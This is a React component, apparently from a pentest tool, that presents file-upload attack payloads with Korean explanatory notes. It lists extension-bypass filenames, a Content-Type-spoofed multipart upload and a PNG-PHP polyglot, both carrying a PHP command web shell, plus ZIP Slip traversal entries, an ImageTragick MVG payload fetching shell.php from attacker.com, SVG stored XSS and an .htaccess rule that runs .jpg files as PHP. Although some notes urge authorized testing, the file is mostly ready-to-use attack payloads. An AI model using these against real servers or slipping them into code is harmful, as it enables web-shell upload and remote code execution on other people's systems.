import { DISCLAIMER, Note, Readout } from './shared'

export function FileUploadPayloadBuilder() {
  const extensions = [
    { label: 'PHP 기본', code: '.php' },
    { label: 'PHP 변형', code: '.phtml, .php5, .pht' },
    { label: '이중 확장자', code: '.php.jpg, .php.png, .php.gif' },
    { label: '세미콜론 확장자 파싱', code: 'shell.asp;.jpg' },
    { label: '널 바이트 파싱 (구형 스택)', code: 'shell.php%00.jpg' },
    { label: 'PHP 이중 확장자', code: 'shell.php.jpg' },
    { label: 'JSP / ASPX 이중 확장자', code: 'shell.jsp;.jpg, shell.jsp.jpg, shell.aspx;.png, shell.aspx.png' },
  ]

  const mimeSpoof = `Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/png

<?php system($_GET['cmd']); ?>`

  const polyglot = `\\x89PNG\\r\\n\\x1a\\n<?php system($_GET['cmd']); ?>`

  const zipSlip = [
    { label: '경로 조작 엔트리 이름', code: '../../../var/www/html/shell.php' },
    { label: '생성 명령어', code: 'zip evil.zip "../../../var/www/html/shell.php"' },
    { label: '주의', code: '대부분의 최신 zip 도구는 경로 조작을 차단하므로, 직접 바이너리를 수정하거나 구버전 도구를 사용해야 함' },
  ]

  const imageTragick = `push graphic-context
viewbox 0 0 640 480
fill hsl(0, 0%, 100%)
image over 0,0 "https://attacker.com/shell.php"
pop graphic-context`
  const svgXss = `<svg xmlns="http://www.w3.org/2000/svg" onload="alert('authorized test')"><script>alert('authorized test')</script></svg>`
  const htaccess = `AddType application/x-httpd-php .jpg`

  return (
    <div className="payload-builder">
      <Note>{DISCLAIMER}</Note>
      
      <div className="payload-readout-group">
        <strong className="payload-group-title">확장자 우회 리스트</strong>
        {extensions.map((e, i) => (
          <Readout key={i} title={e.label} value={e.code} wrap="anywhere" />
        ))}
      </div>

      <div className="payload-readout-group">
        <strong className="payload-group-title">SVG 업로드 저장형 XSS</strong>
        <Readout title="SVG 이벤트 / script 예시" value={svgXss} wrap="pre" />
        <Note>SVG가 허용되고 업로드 후 브라우저에서 활성 콘텐츠로 제공될 때 발생할 수 있는 실무 빈발 업로드 취약점 유형입니다. 승인된 격리 테스트 환경에서만 확인하세요.</Note>
      </div>

      <div className="payload-readout-group">
        <strong className="payload-group-title">Apache .htaccess 핸들러 재정의 점검</strong>
        <Readout title="테스트용 핸들러 지시자" value={htaccess} wrap="pre" />
        <Note>.htaccess 업로드가 허용되고 해당 디렉터리에서 override가 활성화된 경우 이후 .jpg 파일이 PHP 처리기로 해석될 수 있습니다. 실제 명령 실행 페이로드 대신 승인된 무해한 카나리 파일로만 검증하세요.</Note>
      </div>

      <div className="payload-readout-group">
        <strong className="payload-group-title">MIME/Content-Type 스푸핑 예시</strong>
        <Readout title="Multipart Form-Data Payload" value={mimeSpoof} wrap="pre" />
        <Note>멀티파트 바디에서 Content-Type을 image/png 등으로 속여 업로드 필터를 우회합니다.</Note>
      </div>

      <div className="payload-readout-group">
        <strong className="payload-group-title">매직바이트 폴리글랏 (PNG-PHP)</strong>
        <Readout title="Hex Representation" value={polyglot} wrap="anywhere" />
        <Note>파일 시작 부분에 PNG 헤더를 붙여 파일 검사기를 속입니다.</Note>
      </div>

      <div className="payload-readout-group">
        <strong className="payload-group-title">ZIP Slip (경로 조작)</strong>
        {zipSlip.map((z, i) => (
          <Readout key={i} title={z.label} value={z.code} wrap="anywhere" />
        ))}
      </div>

      <div className="payload-readout-group">
        <strong className="payload-group-title">ImageMagick / ImageTragick</strong>
        <Readout title="MVG Payload" value={imageTragick} wrap="pre" />
        <Note>MVG 구문의 push graphic-context 등을 이용한 원격 파일 포함/실행 취약점입니다.</Note>
      </div>
    </div>
  )
}

export default FileUploadPayloadBuilder
